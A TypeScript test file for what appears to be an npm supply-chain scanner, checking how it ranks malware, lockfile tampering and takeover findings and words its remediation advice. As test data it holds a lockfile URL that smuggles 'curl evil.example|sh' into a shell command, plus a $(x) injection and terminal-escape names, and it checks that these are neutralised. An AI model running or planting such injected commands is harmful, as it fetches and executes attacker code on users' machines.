import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { actionKind, planActions } from '../src/actions.ts';
import { shellQuote } from '../src/text.ts';
import { parseAllowlist } from '../src/allowlist.ts';
import type { Report } from '../src/scan.ts';
import type { Finding, RatedAdvisory } from '../src/score.ts';
import { hijackOf, hijackScore, signal as make } from '../src/tiers.ts';
import type { Signal } from '../src/types.ts';

const advisory = (over: Partial<RatedAdvisory> = {}): RatedAdvisory => ({
  id: 'GHSA-aaaa-bbbb-cccc',
  cves: [],
  malicious: false,
  severity: 'HIGH',
  cvss: { score: 7.5, version: '3.1', vector: '' },
  summary: 'Prototype pollution',
  ...over,
});

const finding = (over: Partial<Finding> = {}): Finding => ({
  name: 'pkg',
  version: '1.0.1',
  dev: false,
  paths: ['node_modules/pkg'],
  signals: [],
  hijackScore: 0,
  malicious: false,
  kev: false,
  failing: true,
  advisories: [advisory()],
  ...over,
});

const signal = (code: Signal['code'], extra: { url?: string } = {}): Signal => make(code, `${code} text`, extra);

const withSignals = (signals: Signal[], over: Partial<Finding> = {}) =>
  {
  const hijack = hijackOf(signals);
  return finding({ signals, ...(hijack && { hijack }), hijackScore: hijackScore(signals), advisories: [], ...over });
};

const report = (findings: Finding[], lockfile = 'package-lock.json'): Report => ({
  tool: 'deepwatch',
  version: '0.1.0',
  generatedAt: '2026-12-21T00:00:00.000Z',
  lockfile,
  failOn: 'suspect',
  failed: findings.some((f) => f.failing),
  summary: { packages: 1, checked: 1, notChecked: 0, vulnerable: 0, flagged: 0, lockfileIssues: 0, contentChecked: 0, failing: 0, allowed: 0 },
  warnings: [],
  findings,
});

describe('the advice for malware', () => {
  it('states that machines are compromised only when an advisory says it is malware', () => {
    const steps = (f: Finding) => planActions(report([f]))[0]?.steps.join(' ') ?? '';
    const removed = withSignals([signal('removed')]);
    const known = { ...removed, malicious: true, advisories: [advisory({ malicious: true })] };
    assert.match(steps(known), /installed it is compromised: rotate/);
    // Still "do not install" and still a reason to rotate, but not a fact.
    assert.doesNotMatch(steps(removed), /is compromised/);
    assert.match(steps(removed), /^Do not install it\..*the author may have withdrawn it.*as compromised, and rotate/);
  });
});

describe('actionKind', () => {
  it('puts malware first: a malware advisory, or a version npm removed', () => {
    assert.equal(actionKind(finding({ malicious: true, kev: true })), 'malware');
    assert.equal(actionKind(withSignals([signal('removed')])), 'malware');
    assert.equal(actionKind(withSignals([signal('never-published')], { malicious: true })), 'malware');
  });

  it('then a lockfile URL that is not what it should be', () => {
    assert.equal(actionKind(withSignals([signal('lockfile-url-mismatch')], { kev: true })), 'tampered');
    const both = withSignals([signal('lockfile-hash-conflict'), signal('new-install-script')]);
    assert.equal(actionKind(both), 'tampered', 'the advice for a hijack leaves lockfile signals out');
    assert.ok(planActions(report([both]))[0]?.why.includes(signal('lockfile-hash-conflict').text));
  });

  it('then a likely takeover, before a KEV vulnerability', () => {
    const takeover = [signal('new-install-script'), signal('fresh')];
    assert.equal(actionKind(withSignals(takeover, { kev: true })), 'hijack');
    assert.equal(actionKind(withSignals([signal('lockfile-no-integrity'), signal('obfuscated-code')])), 'hijack');
    assert.equal(actionKind(finding({ kev: true, signals: [signal('fresh')], hijack: { level: 'review', because: ['fresh'] } })), 'kev');
  });

  it('then signals that only add up together, and then a vulnerability', () => {
    assert.equal(actionKind(finding()), 'advisory');
    assert.equal(actionKind(finding({ signals: [signal('fresh')], hijack: { level: 'review', because: ['fresh'] } })), 'advisory');
    assert.equal(actionKind(withSignals([signal('new-install-script')])), 'hijack');
    assert.equal(actionKind(withSignals([signal('lockfile-http'), signal('lockfile-no-integrity')])), 'tampered');
    assert.equal(actionKind(withSignals([signal('lockfile-http'), signal('typosquat')])), 'tampered');
    assert.equal(actionKind(withSignals([signal('lockfile-http'), signal('obfuscated-code')])), 'hijack');
    const [mixed] = planActions(report([withSignals([signal('lockfile-http'), signal('typosquat')])]));
    assert.deepEqual(mixed?.why, ['lockfile-http text', 'typosquat text'], 'all that it took to fail');
  });
});

describe('planActions', () => {
  it('lists failing findings only, most serious kind first', () => {
    const actions = planActions(
      report([
        finding({ name: 'vuln' }),
        finding({ name: 'ok', failing: false }),
        withSignals([signal('lockfile-url-mismatch')], { name: 'tampered' }),
        finding({ name: 'evil', malicious: true, advisories: [advisory({ malicious: true })] }),
      ]),
    );
    assert.deepEqual(actions.map((a) => `${a.kind} ${a.pkg}`), [
      'malware evil@1.0.1',
      'tampered tampered@1.0.1',
      'advisory vuln@1.0.1',
    ]);
  });

  it('tells how to upgrade away from malware, or to remove it, and to rotate secrets', () => {
    const evil = { malicious: true, advisories: [advisory({ malicious: true })] };
    const [fixed] = planActions(report([finding({ ...evil, fix: '1.0.2' })]));
    assert.match(fixed?.steps[0] ?? '', /Upgrade to 1\.0\.2, or drop the package that depends on it/);
    const [unfixed] = planActions(report([finding({ ...evil, dev: true })]));
    assert.equal(unfixed?.pkg, 'pkg@1.0.1 (dev)');
    assert.match(unfixed?.steps[0] ?? '', /Remove it/);
    assert.match(unfixed?.steps.at(-1) ?? '', /rotate the tokens and keys/);
    assert.match(unfixed?.why[0] ?? '', /^GHSA-aaaa-bbbb-cccc: Prototype pollution, https:\/\/osv\.dev\/vulnerability\/GHSA-aaaa-bbbb-cccc$/);
  });

  it('gives the git command that finds a lockfile change, quoting what came from outside', () => {
    const url = 'registry.npmjs.org/@evil/pkg/-/pkg-1.0.1.tgz';
    const [a] = planActions(report([withSignals([signal('lockfile-url-mismatch', { url })])], 'my app/package-lock.json'));
    assert.equal(a?.steps[1], `Find the change: git log -p -S ${url} -- 'my app/package-lock.json'`);

    // A URL a shell would read as more than a string is left out of the command.
    const nasty = "evil.example/x';curl evil.example|sh;'.tgz";
    const [b] = planActions(report([withSignals([signal('lockfile-undeclared-url', { url: nasty })])]));
    assert.equal(b?.steps[1], 'Find the change: git log -p -- package-lock.json');
  });

  it('names the package that a source comes in through, without vouching for it', () => {
    const f = withSignals([signal('lockfile-undeclared-url', { url: 'git@github.com/x/pkg.git' })], { introducedPath: ['a@1.0.0', 'b\u202e@2.0.0', 'pkg@1.0.1'] });
    const text = (g: Finding) => planActions(report([g])).flatMap((a) => [...a.why, ...a.steps]).join('\n');
    assert.match(text(f), /The lockfile says that b @2\.0\.0 asks for it\. Whoever changes the lockfile can write that too\./);
    assert.match(text(f), /Do not install from this lockfile[^]*Compare with the package\.json that b @2\.0\.0 has on the registry\..* --allowlist/);
    // Of several copies, the chain may lead to another one.
    assert.doesNotMatch(text({ ...f, paths: ['node_modules/pkg', 'node_modules/c/node_modules/pkg'] }), /asks for it/);
    assert.doesNotMatch(text({ ...f, introducedPath: ['pkg@1.0.1'] }), /asks for it/);
    assert.doesNotMatch(text(withSignals([signal('lockfile-url-mismatch')], { introducedPath: ['a@1.0.0', 'pkg@1.0.1'] })), /asks for it/);
  });

  it('prints the --registry option for a registry it was not told about, as a condition', () => {
    const steps = (url: string, more: Signal[] = []) => planActions(report([withSignals([signal('lockfile-foreign-host', { url }), ...more])]))[0];
    const a = steps('registry.npmmirror.com/pkg/-/pkg-1.0.1.tgz');
    assert.equal(a?.steps[2], 'Only if you know this registry and your project uses it on purpose, trust it: scan with --registry https://registry.npmmirror.com');
    assert.match(a?.steps[3] ?? '', /^Otherwise regenerate the lockfile/);
    // Nobody should paste it without reading the condition.
    assert.doesNotMatch(a?.commands.join('\n') ?? '', /--registry/);
    const option = (url: string) => /--registry (.*)$/m.exec(steps(url)?.steps.join('\n') ?? '')?.[1];
    assert.equal(option('repo.example:8443/api/npm/npm/pkg/-/pkg-1.0.1.tgz'), 'https://repo.example:8443/api/npm/npm');
    assert.equal(option('repo.example/download/pkg/1.0.1/abc'), 'https://repo.example');
    assert.equal(option("repo.example/$(x)'/pkg/-/pkg-1.0.1.tgz"), undefined);
    assert.doesNotMatch(planActions(report([withSignals([signal('lockfile-url-mismatch', { url: 'registry.npmjs.org/x' })])]))[0]?.steps.join() ?? '', /--registry/);
  });

  it('suggests pinning the previous version and diffing against it for a likely takeover', () => {
    const takeover = withSignals([signal('new-install-script'), signal('new-publisher')], { previous: '1.0.0' });
    const [a] = planActions(report([takeover]));
    assert.equal(a?.kind, 'hijack');
    assert.deepEqual(a?.steps, [
      'Hold it back: pin 1.0.0 (npm overrides, Yarn resolutions, pnpm.overrides) until it is checked.',
      'See what changed: npm diff --diff=pkg@1.0.0 --diff=pkg@1.0.1',
      'Look into it: deepwatch inspect pkg@1.0.1',
      'If it turns out to be malicious and was installed with install scripts on, rotate the tokens and keys it could read.',
    ]);
    const [b] = planActions(report([withSignals([signal('new-publisher'), signal('new-dependency')])]));
    assert.deepEqual(b?.steps, [
      'Hold it back to the version before it until it is checked.',
      'Look into it: deepwatch inspect pkg@1.0.1',
    ]);
  });

  it('says what is known about lost provenance, and how to accept the risk', () => {
    const [a] = planActions(report([withSignals([signal('fresh'), signal('provenance-dropped')], { previous: '1.0.0' })]));
    const entry = '{"package":"pkg@1.0.1","ids":["provenance-dropped"],"reason":"","expires":"2026-12-28"}';
    assert.equal(a?.kind, 'hijack');
    assert.deepEqual(a?.why.slice(2), [
      'What is known: CI built and published 1.0.0 with provenance, and this version has none.',
      'What is not: a maintainer may have published it by hand, or somebody has a stolen token. The registry does not tell which.',
    ]);
    assert.match(a?.steps[0] ?? '', /^Wait: it no longer blocks once the release is older than the cooldown/);
    assert.equal(a?.steps[1], 'See what changed: npm diff --diff=pkg@1.0.0 --diff=pkg@1.0.1');
    assert.ok(a?.steps[3]?.endsWith(`with your reason: ${entry}`));
    assert.ok(a?.commands.includes(entry), 'on a line of its own');
    // As it is the entry is refused: somebody has to write the reason.
    assert.throws(() => parseAllowlist(`{"allow":[${entry}]}`, 'a.json'), /"reason" must say why/);
    assert.equal(parseAllowlist(`{"allow":[${entry.replace('"reason":""', '"reason":"asked"')}]}`, 'a.json').length, 1);

    const [stays] = planActions(report([withSignals([signal('fresh'), signal('provenance-dropped'), signal('new-dependency')], { previous: '1.0.0' })]));
    assert.match(stays?.steps[0] ?? '', /^Wait until the release is older/, 'waiting alone does not clear it');
    const [more] = planActions(report([withSignals([signal('fresh'), signal('provenance-dropped'), signal('new-install-script')], { previous: '1.0.0' })]));
    assert.equal(more?.allowEntry, undefined, 'accepting it would not be enough');
  });

  it('says to check the name and version npm never had, not to rotate tokens', () => {
    const missing = withSignals([signal('never-published'), signal('typosquat')], { introducedBy: ['pkg@1.0.1'] });
    const [a] = planActions(report([missing]));
    assert.equal(a?.kind, 'missing');
    assert.deepEqual(a?.steps, [
      'Do not install it: whoever publishes it first decides what you get. Check the name and the version in package.json.',
      'Find the change: git log -p -- package-lock.json',
      'Then regenerate the lockfile from package.json and review the diff.',
    ]);
  });

  it('names the advisories that meet the policy, with their numbers', () => {
    const likely = advisory({ id: 'GHSA-likely', cvss: { score: 5.3, version: '3.1', vector: '' }, epss: { epss: 0.21, percentile: 0.97 } });
    const vulnerable = finding({ advisories: [advisory(), likely] });
    const why = (failOn: Report['failOn']) => planActions({ ...report([vulnerable]), failOn })[0]?.why;
    assert.deepEqual(why('epss:0.1'), [
      'GHSA-likely (CVSS 5.3 MEDIUM, EPSS 21%): Prototype pollution, https://osv.dev/vulnerability/GHSA-likely',
      'and 1 more advisory',
    ]);
    assert.match(why('cvss:7')?.[0] ?? '', /^GHSA-aaaa-bbbb-cccc \(CVSS 7\.5 HIGH, no EPSS score\): /);
  });

  it('says whether a KEV vulnerability has a fix', () => {
    const kev = { kev: true, advisories: [advisory({ kev: { cve: 'CVE-2026-0001', dateAdded: '2026-01-02', knownRansomware: false } })] };
    const [fixed] = planActions(report([finding({ ...kev, fix: '2.0.0' })]));
    assert.match(fixed?.steps[0] ?? '', /^Upgrade to 2\.0\.0: this vulnerability is exploited in the wild/);
    assert.match(fixed?.why[0] ?? '', /in CISA KEV since 2026-01-02/);
    const [unfixed] = planActions(report([finding(kev)]));
    assert.match(unfixed?.steps[0] ?? '', /^No fixed version yet/);
  });

  it('prints names from the lockfile safely', () => {
    const [a] = planActions(report([finding({ name: 'pkg\u001b[2J\u202e', paths: ['node_modules/\u001bx'] })]));
    assert.equal(a?.pkg, 'pkg [2J @1.0.1');
    assert.equal(a?.at, 'node_modules/ x');
  });
});

describe('shellQuote', () => {
  it('leaves plain arguments alone and single-quotes the rest', () => {
    assert.equal(shellQuote('--diff=@s/n@1.0.0'), '--diff=@s/n@1.0.0');
    assert.equal(shellQuote('a b'), "'a b'");
    assert.equal(shellQuote("it's $(x)"), `'it'\\''s $(x)'`);
  });
});

describe('advice for a package that comes in through something else', () => {
  const malware = advisory({ id: 'MAL-2026-1', malicious: true, severity: undefined });
  it('names what pulls a transitive package in, and how to force a fix', () => {
    const [a] = planActions(report([finding({ fix: '1.0.2', introducedBy: ['app-kit@3.0.0', 'tool@1.0.0'], introducedByCount: 7 })]));
    assert.equal(a?.via, 'comes in through app-kit@3.0.0, tool@1.0.0 and 5 more');
    assert.match(a?.steps[0] ?? '', /^Upgrade to 1\.0\.2: upgrade app-kit@3\.0\.0, tool@1\.0\.0 and 5 more to a release that pulls it in, or force it with npm overrides/);
    const [m] = planActions(report([finding({ malicious: true, advisories: [malware], introducedBy: ['app-kit@3.0.0'], introducedByCount: 1 })]));
    assert.equal(m?.steps[0], 'Do not install it. Remove it: upgrade or drop app-kit@3.0.0, which pulls it in.');
  });

  it('says a direct dependency is one, and keeps the general advice without a graph', () => {
    const [d] = planActions(report([finding({ malicious: true, advisories: [malware], introducedBy: ['pkg@1.0.1'], introducedByCount: 1 })]));
    assert.equal(d?.via, 'a direct dependency');
    assert.equal(d?.steps[0], 'Do not install it. Remove it: take it out of package.json.');
    const [n] = planActions(report([finding({ fix: '1.0.2' })]));
    assert.equal(n?.via, undefined);
    assert.equal(n?.steps[0], 'Upgrade to 1.0.2.');
  });
});

